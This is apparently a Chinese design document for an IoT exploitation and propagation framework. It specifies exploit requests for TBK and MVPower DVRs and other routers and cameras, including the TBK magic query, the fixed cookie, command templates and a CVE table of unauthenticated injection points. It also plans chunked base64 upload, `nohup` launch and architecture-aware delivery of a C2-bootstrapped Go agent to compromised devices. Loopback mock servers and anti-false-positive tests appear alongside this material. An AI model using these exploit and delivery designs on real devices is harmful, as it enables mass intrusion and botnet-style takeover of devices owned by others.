   - 请求体必须为空（`Content-Length: 0`）；不要用 POST body 放 `mdb/mdc`；固定 cookie 只有 `uid=1`，不附带用户名/口令。
4. 读取响应（上限 1 MiB），在 body 中找本次 nonce；支持正文是目录列表+输出+`unknown operator...` 的混合文本。只有本次 nonce 以独立输出形式出现才 `Success=true`；如果只看到 `unknown operator` 或静态页面 → `no_execution_signal`。若 404/410 → `device_rsp_not_candidate`；连接/超时按公共分类。
5. 返回 `TBKHTTPExecutor`（kind `tbk-dvr-http`）。

#### 3.6.6 注入语法与参数化注意

- 规范魔数为 `___S_O_S_T_R_E_A_MAX___`；不要实现 `__RUx...` 猜测值，也不要尝试无来源的 `cmd` 变体。
- `mdb` 在公开 PoC 中为固定 `sos`；`mdc` 为注入参数。`opt=sys` 固定。query 顺序建议与公开 PoC 一致：`opt=sys&cmd=<MAGIC>&mdb=sos&mdc=<ENC>`。
- 响应中 `unknown operator:<原始 mdc>` 会把命令回显在 body 中。**标记解析必须排除命令回显区**：证明用 `echo <NONCE>` 时 nonce 会同时出现在 `unknown operator:` 行，若仅用 `strings.Contains(body, nonce)` 会在命令未执行时误报。必须验证输出形态：
  - 证明阶段：要求 nonce 出现在“命令回显行以外”的位置，例如独立一行/位于目录列表之前的输出块；更强做法是用不可出现在 `mdc` 原文中的标记（例如 shell 拼接产生的 `ATOMIC_`+`TBK_`+nonce）并要求页首/末尾布局。由于响应结构是混合文本，建议服务端输出包裹标记 `echo __ATOMIC_B_<nonce>__; echo <proof>; echo __ATOMIC_E_<nonce>__`；`unknown operator` 回显行会包含这些字面标记，仍可能误命中，因此解析器应定位 **成对的标记行**（行首/行尾独立匹配）或要求输出块中不含 `unknown operator:` 前缀的行。
  - 这是 TBK 最关键的反误报点：仅匹配 nonce 子串会被回显行欺骗。建议 mock 专门覆盖“命令被拒/未执行但 `unknown operator` 仍回显”场景，必须 `no_execution_signal`。
- `mdc` 编码：`url.QueryEscape` 产生的 `+` 可能被目标当作字面加号；统一自定义 `percentEncode`（unreserved `A-Z a-z 0-9 - . _ ~` 不编，其余 `%XX` 大写，空格 `%20`）。
- 不接受 job 透传的原始 `cmd`；`Run` 只接受 worker 可信命令并在模板内做安全校验。证明/上传命令不含未编码的 `&`、不写配置。

#### 3.6.7 Executor `tbk-dvr-http`

- `Run(cmd)`：
  - 生成 begin/end 标记；最终 `mdc` 命令模板要适配响应解析，例如 `echo __ATOMIC_B_<nonce>__; { cmd; } 2>&1; echo __ATOMIC_E_<nonce>__:$?`。
  - 发送同一 POST；从 body 提取成对标记之间的 stdout，解析 `$?`。响应可能把命令回显在 `unknown operator:` 行；解析器只取标记作为独立输出行的区段，或从末尾剥离该行后取第一段真实输出。
  - 输出上限 1 MiB，单次超时（调用方给定，最小 2 s）。
- `Upload`：384 字节原始块 → base64 512 字节 → `printf '%s' '<B64>' | base64 -d >> '<part>'`；逐块核对退出码/标记。完成后 chmod/mv。失败删 part/remotePath；限制默认 2 MiB、可配置上限 4 MiB。
- `Close`：mutex + closed；不保留连接（HTTP client 可复用 transport，但每次请求独立）。
- `DeliveryReady`：探测 `base64`、`sha256sum`、`nohup`、`uname -m`、可用 tmpfs；满足且 artifact 大小在限制内才交给 `Deliver`。

#### 3.6.8 Cleanup

- 证明无文件写入；Upload 失败只删自己的临时路径；`Deliver` 失败调用 `rm -f -- '<remotePath>'`。不重启 DVR、不改录像配置、不删除设备已有文件。

#### 3.6.9 Mock 与测试

Mock 设计：

- `GET /`：返回 `AHD Login`、`TBK DVR`、`/device.rsp` 引用；`Server: GNU rsp/1.0`。负例返回 nginx 页或 404 `/device.rsp`。
- `GET /device.rsp`：返回 200（候选）；或 404（非候选）。记录无 `cmd/mdb/mdc`、无 Cookie。
- `POST /device.rsp`：核对 query 中 `opt=sys`、`cmd=___S_O_S_T_R_E_A_MAX___`、`mdb=sos`、`Cookie: uid=1`、`Content-Length: 0`/空 body。
  - 解析 `mdc`，**只接受**测试预登记的 echo 标记/包裹模板；模拟输出 `ATOMIC...` 与末尾 `unknown operator:<raw mdc>`（用于测试反误报）。
  - 新增负例路由：命令被拒绝，仅返回 `unknown operator:...<raw mdc>`，其中含 nonce 子串但无独立输出行 → 插件必须判 `no_execution_signal`，不能 `Success=true`。
  - 不执行任何系统命令、不调用 shell、不写主机文件。

测试用例：

1. 旧测试重命名/拆分：`TestTBKDVRCheckOnlyCandidate` 仍断言默认 Check 无注入、Exploit 不在 check-only 模式被调用（用 Enumerator 的 `EnableExploit=false` 测试）；不再断言启用模式 Exploit 零请求。
2. 新 `TestTBKDVRExploitAndExecutor`：`EnableExploit=true` 的 Enumerator → mock 收到 POST + 固定 cookie + 正确 magic → `Success=true`；`Executor.Kind()=="tbk-dvr-http"`；`Run("echo ...")` stdout 精确；`Upload` 分块后 mock 计算 SHA-256 等于源；`Close` 后拒绝。
3. 反误报：mock 只回显 `unknown operator:...<nonce>` → `Success=false, ErrorClass="no_execution_signal"`，无 Executor。
4. 错误 magic（包含 `__RUx...`）→ mock 拒绝且插件不发猜测值；字段缺失/`mdc` 双编码/`+` 代替空格均失败。
5. 超长 body 截断、慢响应、畸形 HTTP、跨端口重定向不跟随；401/403 或 404/410 分类；`ctx` 取消。
6. worker 集成（可后置）：`deliverySupportedKind("tbk-dvr-http")==true`；带 mock Executor/小 artifact 验证 `Deliver` 的 upload→sha256→nohup；校验失败只删上传路径。

---

## 4. P1 简表（检测与利用难度）

> 说明：P1 的价值不等于 P0；这里只做筛选和防止误表述。难度以“在现有插件框架内做成可靠 candidate/Exploit”为口径，不是漏洞评分。

| CVE / 设备 | 入口与前提（核实要点） | 检测难度 | 利用难度 | 建议与依赖 |
|---|---|---:|---:|---|
| **CVE-2018-10561** GPON 认证绕过（独立项） | `GET /diag.html?images/`、`/menu.html?images/`；基线需为 401/302 登录挑战才有“绕过”语义 | 低（只读对比） | 低，但**本身无 RCE** | 已作为 P0-3 的第一阶段复用；独立插件只做资产/认证绕过成果，不宣称命令执行 |
| **CVE-2024-12847** Netgear DGN1000 <1.1.00.48（DGN2000v1 亦被 EDB-43055 提及） | `GET /setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=<cmd>&curpath=/&currentsetting.htm=1`；无认证；公网常见 8080、默认也常 80；`GET /setup.cgi` 看 `WWW-Authenticate` 是否含 DGN1000 | 低（GET 挑战/指纹） | 低–中（公开模块，输出未必回显，可能需 callback） | **P1 第一优先**；与 CVE-2016-6277 分开建插件；端口元数据同时列 80/8080 |
| **CVE-2016-6277** Netgear R6250/R6400/R6700/R6900/R7000/R7100LG/R7300DST/R7900/R8000/D6220/D6400/D7000 等 | 漏洞在 `cgi-bin/` **path info** 中的 shell 元字符；公开利用常针对 8443（Wicked 对 R7000/R6400）；部分型号需特定固件/服务 | 中（型号/固件/端口多） | 中（路径解析/命令编码/CSRF 语义；不是 DGN1000 的 setup.cgi） | 与 DGN1000 合并为“Netgear 命令注入”家族但不同指纹/入口；先做只读型号表 + 单插件 profile |
| **CVE-2025-34043** Vacron NVR v1.4 | 未授权 `GET /board.cgi?cmd=<command>`（SSD 2017 原文；2025 CVE 追溯）。返回通常直接含命令输出 | 低（`/board.cgi?cmd=...` 只读指纹/echo） | 低（若 stdout 回显） | 价值高、工程简单；可升为 P0 候补；注意 2025 CVE 对应旧 2017 披露，不要称 2025 才发现 |
| **CVE-2016-15047** AVTECH（CloudSetup.cgi 机型） | CNA：**authenticated** `GET /cgi-bin/supervisor/CloudSetup.cgi?exefile=<cmd>`，root；缓解于 2017 初但无明确版本范围 | 中（先认证/确认 CloudSetup） | 中（需 HTTP 会话；旧机 `/cgi-bin/nobody`/`.cab` bypass 可降低门槛但属另一组问题） | 依赖 P1 HTTP auth connector；不要写成未授权；可先用 `Machine.cgi?action=get_capability` 只读指纹 |
| **CVE-2017-18368** Zyxel P660HN-T1A v1（TrueOnline 固件 7.3.15.0 v001 / 3.40(ULM.0)b31） | 未授权 `ViewLog.asp` 的 `remote_host`（Remote System Log forwarding）命令注入；HTTP 80；KEV 2023-08-07 | 低–中（固件/ISP 定制指纹） | 低–中（公开 PoC；盲/回显待验证） | **P1 高价值**；与 CVE-2017-6884（诊断 `ping_ip`，需认证）严格分号 |
| **CVE-2015-2051** D-Link DIR-645 Rev.Ax ≤1.04b12（HNAP 族） | `GET /HNAP1/` + `SOAPAction: http://purenetworks.com/HNAP1/GetDeviceSettings/\`<cmd>\``；公开模块为 blind；KEV 2022-02-10 | 低（HNAP 指纹 + GetDeviceSettings 无注入） | 中（blind、header 不能随便含 `/`，需 callback；同族多型号不同 CVE 要分开） | 适合做 HNAP/header 注入基元；不要把 DIR-645 的结果外推到所有 HNAP 设备 |
| **CVE-2023-1389** TP-Link Archer AX21 <1.1.4 Build 20230219 | 未授权 `POST /cgi-bin/luci;stok=/locale`，表单 `operation=write&...&country=<injection>`（NVD 描述 country 表单） | 低–中（型号/固件须准确；端口 80/443） | 低–中（root `popen`；可能盲，需 callback/读回） | P1 高价值；固件版本边界和表单字段需以 Tenable 公告为准；不要和 TL-WR 系列混插件 |
| **CVE-2023-33538** TP-Link TL-WR940N v2/v4、TL-WR841N v8/v10、TL-WR740N v1/v2（EoL） | 认证后 `/userRpm/WlanNetworkRpm.htm` 的 `ssid1` 进入 `iwconfig`；KEV 2025-06-16；Unit 42 观察到野外样本用错参数 `ssid` 导致失败 | 中（需会话/型号） | 中高（需登录+CSRF，字段/固件差异；实际成功率被质疑） | 依赖 P1 HTTP auth；先做 detection 和字段正确性 mock；不要宣传“一键通杀” |
| **CVE-2018-5767** Tenda AC15 V15.03.1.16_multi | 未授权 `Cookie: password=<超长>` 触发 `sscanf`/buffer overflow；需 ROP、加入 `.gif` 绕过、ASLR 暴力与 watchdog 重启 | 低（版本/HTTP 指纹） | **高**（内存破坏 + ROP + ASLR/ABI；不能靠通用 echo 证明） | 不作为 P0；需要固件/栈布局专门研究，mock 只能验证协议层，不证明真机可利用 |
| **CVE-2021-36260** Hikvision 多款 IPC/NVR Web Server | 未授权 `PUT /SDK/webLanguage`，XML `<language>$(cmd)</language>`；命令在 tar/升级处理中执行，输出可重定向到 web 可读路径（如 `/webLib/x`）后 GET 读回；KEV 2022-01-10 | 中（需要 PUT/XML 主动证明；不能用普通登录页断言） | 中高（机型/固件/输出路径/写入权限差异；公开 PoC 成熟但非一请求一 echo） | P1 高价值但需专门 Executor/文件读回与清理；先做模型/固件表 + mock，不要归入“简单 HTTP 注入” |
| **CVE-2021-33044 / CVE-2021-33045** Dahua IPC/NVR/XVR/VTH/VTO 等 | 登录阶段认证绕过，通常 DHIP/HTTP(S) `global.login` JSON；33044 为 `clientType: NetKeyboard`，33045 为指定 loopback 设备方式（不同触发字段）。返回 session/keepAlive | 中（需协议构造；不能只扫 80 登录页） | 中（**仅认证绕过**；后续需已有功能/接口才能执行/取数，不是命令注入 RCE） | P1/P2 视需求；与 Hikvision RCE 严格区分；先实现只读/无害 session 检测，不自动改配置 |

**P1 排序建议**：DGN1000 CVE-2024-12847 与 Zyxel CVE-2017-18368、Vacron CVE-2025-34043 是性价比最高的下一批（低门槛、输出/回调路径清晰）；D-Link HNAP 与 TP-Link CVE-2023-1389 作为共享 HTTP/SOAP 基元的第二批；AVTECH、TP-Link CVE-2023-33538 等依赖认证连接器；Tenda 与 Dahua 不应为了数量硬塞进 P0 风格的一键插件。

---

## 5. 架构感知投递：从指纹到可用 agent 产物

### 5.1 当前实现事实（必须按实际构建判断）

| 目标/能力 | `scripts/build-all.ps1 -Matrix` 声明 | 当前仓库实际产物 | 结论 |
|---|---|---|---|
| Linux amd64 full | `agent-linux-amd64` | `bin/agent-linux-amd64` 12,705,952 B；`bin/agent.exe` 等存在 | 可直接投递（若目标足够新/内存足够） |
| Linux amd64 core | `agent-core-linux-amd64`（`-tags atomiccore`） | 7,782,560 B | 无后渗透模块，仍约 7.8 MB |
| Linux 386 | `GOARCH=386` | 未构建 | 可按源码构建，但需 SSE2 级 CPU；老 i586 不保证 |
| Linux armv5 | `GOARCH=arm GOARM=5` full | 未构建 | 支持 ARMv5 EABI；无 ARMv4 |
| Linux armv7 | `GOARCH=arm GOARM=7` full | 未构建 | 支持 ARMv7；ARMv6 无专属目标 |
| Linux arm64 | `GOARCH=arm64` full | 未构建 | 支持 AArch64；不适用于 32-bit ARM 用户态 |
| Linux mips / mipsle core | `GOMIPS=softfloat`, `-tags atomiccore` | 未构建 | **仅 core、仅软浮点**；full 被 `modernc.org/sqlite` 阻塞（脚本注释） |
| ppc/sparc/m68k/sh4/arc/mips64/riscv | 无 | 无 | 不支持，不得投递 |

其他硬事实：

- [`go.mod`](../go.mod#L1-L10)：`go 1.27.5`；Go 静态二进制的运行时/系统调用面向较新 Linux，老 2.6.x 内核（如 HG532e `2.6.21.5`）不在支持范围。**不要**仅凭 `uname -m=mips` 就认为可跑 Go agent。
- [`build-all.ps1`](../scripts/build-all.ps1#L62-L98) 的 Matrix 只生成普通二进制，不写 bootstrap 配置；[`build-bootstrapped-agent.ps1`](../scripts/build-bootstrapped-agent.ps1#L37-L48) 可注入 `-X main.defaultC2/EnrollID/EnrollToken/Pin`，但当前只接受 GOOS/GOARCH/GOARM/GOMIPS 与 `-Experimental`，**没有 `-Core`/`-Tags atomiccore` 选项**；为 MIPS 构建 bootstrapped core 需先补该选项。
- 普通裸启动 artifact 若没有编译期 bootstrap，`agent` 的 `defaultC2` 等为空，`New` 会拒绝配置；这就是为什么“上传成功”不等于“上线”。变体构建时必须走 bootstrap 脚本并签名；enrollment token 是机密，只在构建环境使用，不进入日志/报告/文档。
- `TargetRuntime` 探测必须全部只读：`uname -m`、`uname -s`、`cat /proc/cpuinfo`、`cat /proc/version`、`cat /proc/meminfo`、`df -k <dir>`、`command -v sha256sum/nohup/base64`、`cat /etc/openwrt_release`（若有）。不要为了探测安装工具、写 `/tmp` 或重启进程。

### 5.2 推断来源与置信度

| 来源 | 能推断什么 | 不能推断什么 | 处理 |
|---|---|---|---|
| HTTP `Server`/标题/型号 | 设备家族、厂商、部分固件（如 `JAWS/1.0` → MVPower 测试固件 ARMv7l；`GNU rsp/1.0` → TBK） | CPU 架构/位数/ABI；同型号可有不同硬件版本 | 只作**弱提示**或 mock 路由选择；不能单独决定 artifact |
| 固件/型号表 | 已知参考硬件（HG532e Ralink RT63365E MIPS 34Kc 大端；DSL-2750B 公开模块列 mipsbe/mipsel 两个目标） | 所有 OEM/改版；DSL-2750B 单凭型号不能选端序 | 仅作为 profile 建议；必须由 shell `uname`/ELF 头确认 |
| Telnet banner / `uname -a` | 内核版本、字符串 `mips`/`armv7l`/`aarch64` 等 | `uname -m` 的 `mips` 不总等于大端；ARM 用户态 ABI/硬浮点不一定明确 | 取最高可用证据；MIPS 端序不明确时需读 ELF 头或拒绝自动投递 |
| 只读 shell 探针（GET RCE 后） | `uname -m`、`/proc/cpuinfo` 的 `machine/system type/isa`、`opkg print-architecture`、`/proc/version`、内存/工具可用性 | Go runtime/内核兼容性最终仍需实测；`/proc/cpuinfo` 在部分精简内核缺失 | 作为 `RuntimeAwareExecutor.Runtime()` 的证据；置信度按来源分级 |

### 5.3 映射表

| 目标证据（示例） | 建议 artifact | 构建标签/约束 | 允许自动投递？ |
|---|---|---|---|
| `x86_64` / `amd64`，内核足够新 | `agent-linux-amd64` 或 `agent-core-linux-amd64` | full/core；需 bootstrap | 是（确认工具/内存） |
| `i686`/`i586`/`i386` 且确认 SSE2/PAE 条件 | `agent-linux-386` | full；GO386 默认 SSE2 行为需注意，i586 不保证 | 仅高置信时；否则人工确认 |
| `armv7l` / `armv7` | `agent-linux-armv7` | GOARM=7 full；bootstrap | 是（确认 EABI/硬浮点/VFP） |
| `armv6l`/`armv6` | **无专属目标**；可试 `agent-linux-armv5`（GOARM=5）但标 best-effort | 不自动保证；内核/EABI/硬浮点需确认 | 默认否；仅显式 allowlist 的 lab 配置 |
| `armv5*` / `armv5tel` | `agent-linux-armv5` | GOARM=5 full；bootstrap | 是（确认 EABI） |
| `aarch64`/`arm64` | `agent-linux-arm64` | full；bootstrap | 是（确认 64-bit 内核/用户态） |
| `mips`（大端确认） | `agent-core-linux-mips` | `GOARCH=mips GOMIPS=softfloat -tags atomiccore`；bootstrap 需新增 `-Core` | 仅 core、仅高置信工具/内存；否则否 |
| `mipsel`（小端确认） | `agent-core-linux-mipsle` | `GOARCH=mipsle GOMIPS=softfloat -tags atomiccore` | 同上 |
| `mips64`/`mips64el`、`ppc`、`sh4`、`arc`、`riscv*`、`armv4*` | 无 | — | **否，记录 `executor_unsupported_arch`** |

**端序判定细节**：`uname -m` 在不少 BusyBox 上只回 `mips`，不代表一定 big-endian；若无法用只读方式确认（例如读 `/bin/busybox` ELF header 的 `EI_DATA`，或明确固件资料），不要把 `mips` 与 `mipsle` 任一硬猜。投错端序会得到 `Exec format error`，worker 必须清理后停止，不重试另一架构。

### 5.4 Blob/配置扩展建议

当前 [`Artifact`](../internal/propagation/artifact.go#L20-L47) 只有 `ID/Version/GOOS/GOARCH/SHA256/Size/Data`。建议扩展（或新增并列的 `ArtifactVariant`）：

```go
type ArtifactVariant struct {
    ID, Version        string
    Profile            string // full | core | experimental
    GOOS, GOARCH       string
    GOARM, GOMIPS      string // armv5/7；mips/mipsle 的 softfloat
    Endian             string // little | big | unknown
    MinKernel          string // 由构建基线决定，不靠猜
    Size               int64
    SHA256             string
    Data               []byte
}
```

Job 侧把单一 `ArtifactID` 扩展为 `ArtifactIDs []string`（或多版本 manifest ID），worker 在枚举前下载并验证所有声明签名；`runExploitJob` 在 `ExploitResult.Success` 后从 `Executor` 读取 `TargetRuntime`，再精确选一个 variant。若 job 仍只给单个 `ArtifactID`，保持向后兼容，但仅当 runtime 匹配该 artifact 时投递；不匹配则 `exploited` + `executor_artifact_mismatch`。

### 5.5 投递前只读 preflight 与 `Deliver` 适配

建议 `DeliveryReady(ctx, artifact)` 顺序：

1. `uname -s` 为 Linux；`uname -m` 与 artifact `GOARCH` 匹配；ARM 检查 GOARM/浮点，MIPS 检查端序与 softfloat；不匹配立即 false。
2. `command -v sha256sum`、`command -v nohup`、`command -v base64` 均存在；不存在时记录具体缺失 applet。可选探测 `sha256sum -- /dev/null` 是否接受 `--`（这是只读测试，不创建文件）。
3. `df -k <remoteDir>` 可用空间 > artifact.Size（上传原文件） + 分块/临时开销（约 1.5× 上传缓冲） + 建议 4–8 MiB 运行时余量；`/proc/meminfo` MemAvailable 低于阈值（可按 artifact 大小/设备经验配置）→ 不投。
4. 目标内核版本与构建基线核对（Go 运行时对老内核的兼容风险）；低置信或未知 → 人工确认，不自动投递。
5. 只有全部通过才调用现有 `Deliver`。失败路径不执行 `Upload`，不产生目标临时文件。

现有 `Deliver` 的两条硬编码：

- `sha256sum -- <path>`：BusyBox 若不识别 `--`，可由 Executor 在 `Run` 内只针对该固定命令兼容性改写参数，或在 worker 层通过 `DeliveryHints` 提供不带 `--` 的命令模板；不要篡改任意命令语义。
- `nohup <path> >/dev/null 2>&1 & echo $!`：缺 `nohup` 时需要 worker 允许的 fallback（如 `setsid`/子 shell），并在 `DeliveryResult` 记录实际启动方式；这属于 worker 改造，不应让各 IoT 插件私藏一套启动链。

### 5.6 现实约束：Go agent 不是通用 IoT bot

- 体积：当前 amd64 全量约 12.7 MB、core 约 7.8 MB；MIPS/ARM 变体即使更小也通常在数 MB 级，且上传要分块/base64 临时空间。多数低端摄像头/DVR 只有 32–128 MB RAM、数 MB 可用 `/tmp`；老设备 NAND/flash 仅 4–16 MB。
- 内核/ABI：Go 运行时对内核版本、线程、虚拟内存、epoll/futex 等要求远高于老式 uClibc/BusyBox 固件；HG532e 类 `2.6.21.5` 直接排除。ARM 需 EABI；MIPS 仅软浮点 core；ARMv4/ARMv6/PowerPC/SH4 等无可用产物。
- 因此 P0 的“返回 Executor”应分层：
  1. **协议可执行**（任何成功 RCE 都可返回 one-way 或 direct-output Executor）；
  2. **worker 可投递**（stdout/Upload/工具/架构/内存全部满足，才 `Kind` 入白名单）；
  3. **真实设备可运行**（mock/真实实验柜验证；无这些条件时，报告只写 exploited，不写 agent online）。
- 对于盲注 P0（Huawei/Realtek/D-Link），最现实的第一版是证明 + 非投递 Executor；先把协议层和证据做对，不要为了“能投递”而编造 stdout 通道。

---

## 6. Mock 靶场：统一设计与 Go 骨架

### 6.1 隔离约束

- 仅绑定 `127.0.0.1:0`（内核分配端口），Scope 仅 `127.0.0.1/32`；不访问真实设备、公网回调或外部 DNS；测试进程不设置代理/不加载真实凭据。
- Mock 只解析请求、校验字段、在内存模拟输出；**绝不调用 `os/exec`、`system`、`sh`、`iptables`、`wget`**。收到含 shell 元字符的字段时只按测试预登记的固定模板做匹配/回显模拟。
- 回调测试只用本地 listener；若 mock 要模拟目标回连，只向 `127.0.0.1` 的测试 listener 发 HTTP GET，不解析任意外部 URL。
- 不把真实 token/密码写入测试夹具；需要认证 profile 时用 `TEST_ONLY` 假值。测试结束 `defer srv.Close()`，listener 关闭。

### 6.2 Go `httptest` 骨架（TBK 示例；仅解析、不做 shell）

```go
package exploit

import (
    "fmt"
    "io"
    "net/http"
    "net/http/httptest"
    "net/url"
    "regexp"
    "testing"
)

var safeEcho = regexp.MustCompile(`^echo(?:;echo)? ([A-Za-z0-9_]+)$`)

func newTBKMock(t *testing.T) (*httptest.Server, *[]string) {
    t.Helper()
    var seen []string
    srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
        seen = append(seen, r.Method+" "+r.URL.RequestURI())
        switch r.URL.Path {
        case "/":
            w.Header().Set("Server", "GNU rsp/1.0")
            io.WriteString(w, `<html><title>AHD Login</title>TBK DVR /device.rsp</html>`)
        case "/device.rsp":
            if r.Method == http.MethodGet {
                io.WriteString(w, `{"ret":"ok"}`)
                return
            }
            if r.Method != http.MethodPost || r.Header.Get("Cookie") != "uid=1" ||
                r.ContentLength != 0 || r.URL.Query().Get("cmd") != "___S_O_S_T_R_E_A_MAX___" {
                http.Error(w, "bad request", http.StatusBadRequest)
                return
            }
            q := r.URL.Query()
            if q.Get("opt") != "sys" || q.Get("mdb") != "sos" {
                http.Error(w, "bad sys params", http.StatusBadRequest)
                return
            }
            raw, err := url.QueryUnescape(q.Get("mdc"))
            if err != nil {
                http.Error(w, "bad encoding", http.StatusBadRequest)
                return
            }
            // 仅识别测试登记的安全 echo 模板；绝不执行 raw。
            m := safeEcho.FindStringSubmatch(raw)
            if len(m) != 2 {
                // 模拟“未执行但回显命令”的反例：nonce 可能出现在回显里，但不是输出行。
                fmt.Fprintf(w, "unknown operator:%s\n", raw)
                return
            }
            fmt.Fprintf(w, "%s\nunknown operator:%s\n", m[1], raw)
        default:
            http.NotFound(w, r)
        }
    }))
    t.Cleanup(srv.Close)
    return srv, &seen
}
```

说明：

- 骨架刻意只接受 `echo <safe-char>`，不接受任意命令；其他插件的 mock 用 XML/form 解析器检查固定字段后返回模拟输出，不复制真实 payload。
- 真实测试中 `url.QueryUnescape` 会把 `+` 变成空格；若插件应使用 `%20`，额外断言 `RawQuery` 不含 `+`，并验证没有双重编码。
- 生产插件不能带这个 mock；它只存在于 `_test.go`。

### 6.3 各插件 mock 路由与模拟规则

| 插件 | Mock 路由 | 正向模拟 | 必须覆盖的反例 |
|---|---|---|---|
| Huawei | `GET /`、`GET/POST /ctrlt/DeviceUpgrade_1` | 401 realm 或 200 UpgradeResponse；解析 `<NewStatusURL>/<NewDownloadURL>`、namespace、profile；短 `sleep` 模拟延迟/本地 callback | 普通 nginx 404；错误 URN 500 fault；401 无 auth/profile；畸形 XML；旧 nonce；跨端口 redirect |
| Realtek | `GET /picsdesc.xml`、`GET/POST /wanipcn.xml` | `miniupnpd/1.0 UPnP/1.0` Server；解析 SOAPAction/AddPortMapping 字段；按登记模板模拟 callback/timing；记录 DeletePortMapping | 普通 HTTP；403/401；SOAP fault；不回调（`no_execution_signal`）；NAT cleanup 500；超长/畸形 XML |
| GPON | `GET /diag.html`、`GET /menu.html`、`POST /GponForm/diag_Form`、`POST /GponForm/diag_FORM` | 基线 302 → bypass 200 含 `diag_result`/`XForm`；POST 只提取 `echo <nonce>` 写内存；GET 渲染结果 | 仅 bypass 无注入；补丁后仍 302；大小写路径；错误表单；旧结果；`diag_result` 截断/转义；慢响应/redirect |
| D-Link DSL | `GET /ayefeaturesconvert.js`、`GET /login.cgi` | 版本 1.01–1.03 正向；解析 `RawQuery` 的 `cli`，匹配 `multilingual show';<echo nonce>'` + 字面 `$`；模拟延迟/callback | 1.05/其他型号；无 `cli`；`ping=...` 不触发；双重编码；401 场景；超时/畸形 |
| MVPower | `GET /`、`GET /shell` | `Server: JAWS/1.0` + MVPower/DVR 标题；`/shell` 解码全量 `%XX` 查询，提取登记 echo/包裹模板，返回模拟 stdout | 普通 JAWS 无 MVPower/无 `/shell`；`/shell` 404；无命令即 200 但不含 nonce；编码错误（`+`）；超长/超时 |
| TBK | `GET /`、`GET /device.rsp`、`POST /device.rsp` | `GNU rsp/1.0`；检查 magic/固定 cookie/空 body；解析 `mdc`；按登记 echo 模板输出独立行 + 末尾 `unknown operator`；验 `Delete`/分段上传模拟 | 只回显 `unknown operator`（反误报）；错误 magic `__RUx...`；错误 cookie/非空 body/字段缺失；旧 nonce；截断/慢响应/redirect |

### 6.4 测试矩阵（按插件/层）

| 测试类别 | Huawei | Realtek | GPON | D-Link | MVPower | TBK |
|---|---|---|---|---|---|---|
| Fingerprint 正例/反例 | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| Check 只读、无注入、`Candidate` 非 `Vulnerable` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `EnableExploit=false` 不触碰 Exploit | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| Exploit 仅由本次随机标记/回调/时延确认 | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| direct-output `Run` 标记解析/退出码 | 仅 callback | 仅 callback | ✓ | 否（blind） | ✓ | ✓ |
| 分块 `Upload` + 校验 + `sha256sum` | 仅 callback | 仅 callback | ✓ | 否 | ✓ | ✓ |
| 失败清理/关闭后拒绝 | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| 401/403、SOAP fault/协议错误 | ✓ | ✓ | ✓ | ✓ | n/a | ✓ |
| 超时/取消/畸形响应/超长 body | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| 跨 host:port 重定向不跟随 | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| 任务端到端 mock（Enumerator/worker/Deliver） | 仅 one-way | 仅 one-way | ✓（direct） | 否 | ✓（direct） | ✓（direct） |

补充专项：

1. **反误报**：TBK 的回显行、GPON 的旧 `diag_result`、Huawei 的默认 `HUAWEIUPNP`、MVPower 的 HTML 标题都不能替代本次 nonce。
2. **编码**：D-Link 的 `$`、GPON 的 `%20`/`%3B`、TBK 的 magic 大小写/下划线、MVPower 的 `hex-all` 全部在 mock 里做原始 `RawQuery` 断言。
3. **随机性**：同一 target 连续两次 Exploit/Run 的标记不同；第二次不因第一次残留输出而成功。
4. **边界**：响应 0 字节、64 KiB+、超长行、无 Content-Length、chunked、慢滴流；均不得无限读或无限等。
5. **并发**：同一 Executor 并发 `Run` 由 mutex 串行；不同 target/plugin 由 enumerator 并发，不共享可变标记。
6. **清理**：mock 记录 DeletePortMapping / rm 命令仅针对本次精确路径；测试失败后无残留测试文件。
7. **架构选择单测**：用表驱动 `uname -m`/cpuinfo 样本验证 `mips`、`mipsle`、`armv5tel`、`armv7l`、`aarch64`、`i686`、未知架构映射；端序不明不自动投递。
8. **无真实副作用**：测试禁止 `exec.Command` 的断言可在 mock 包中静态检查；所有 socket 仅 loopback。

---

## 7. 实施顺序与工作量建议

| 阶段 | 内容 | 交付门槛 | 难度/量级 |
|---|---|---|---|
| P0-A | `CheckResult.Candidate` + Enumerator/worker 映射；`targetScopedClient`/marker/percentEncode/XML escape/公共错误枚举 | 既有 17 个插件回归通过；`EnableExploit=false` 无任何注入 | 低–中 / 1–2 人日 |
| P0-B | `HTTPShellExecutor`（Run 标记、分块 Upload、Close、DeliveryReady 接口）；mock/假 artifact 测试 | Run/Upload/校验/清理单测全绿 | 中 / 1–2 人日 |
| P0-C | **TBK `V-25` 升级** | 默认 check-only 保持 candidate；active mock 证明 + `tbk-dvr-http` Executor；反误报用例 | **低–中 / 1 人日** |
| P0-D | **MVPower `V-33`** | 全量编码、直接 echo、分块 Upload、`Deliver` mock 端到端 | **低 / 0.5–1 人日** |
| P0-E | GPON `V-31` | 两阶段 + `diag_result` 轮询/JS 转义 + `gpon-diag-http` | 中 / 2–3 人日 |
| P0-F | Huawei `V-29`、Realtek `V-30`、D-Link `V-32` | 各自 profile/mock；blind 证明；one-way Executor；不误入投递白名单 | 中–高 / 各 2–4 人日 |
| P1-Arch | ArtifactVariant、bootstrap core 开关、架构 resolver、DeliveryReady/worker 适配 | 表驱动单测；无匹配不投递；bootstrap 产物签名入库（机密不入文档） | 中–高 / 2–4 人日 |

**最终推荐 Top 2**：`TBK V-25`（升级）和 `MVPower V-33`。两者都具备直接 stdout、最低协议复杂度、最清晰的 mock 判定，能最早验证“Exploit 返回 Executor 后 worker 真正投递 Linux agent”的完整代码路径；GPON 紧随其后。Huawei/Realtek/D-Link 先交付可信的只读 candidate 与盲证明，不要在缺少 stdout/回调通道时伪装成可投递。

---

## 8. mock 验证与安全限制（汇总）

1. **文档与 mock 不是武器**：本文所有请求只用于回环 mock 验收；生产插件必须另行按授权范围与 lab 策略实现、评审、测试。
2. **只读优先**：Fingerprint/Check 不发写动作；证明命令只用随机 `echo`、短 `sleep` 或受控本地回调；不写配置文件、不刷固件、不创建持久用户/服务、不下载持久化文件。
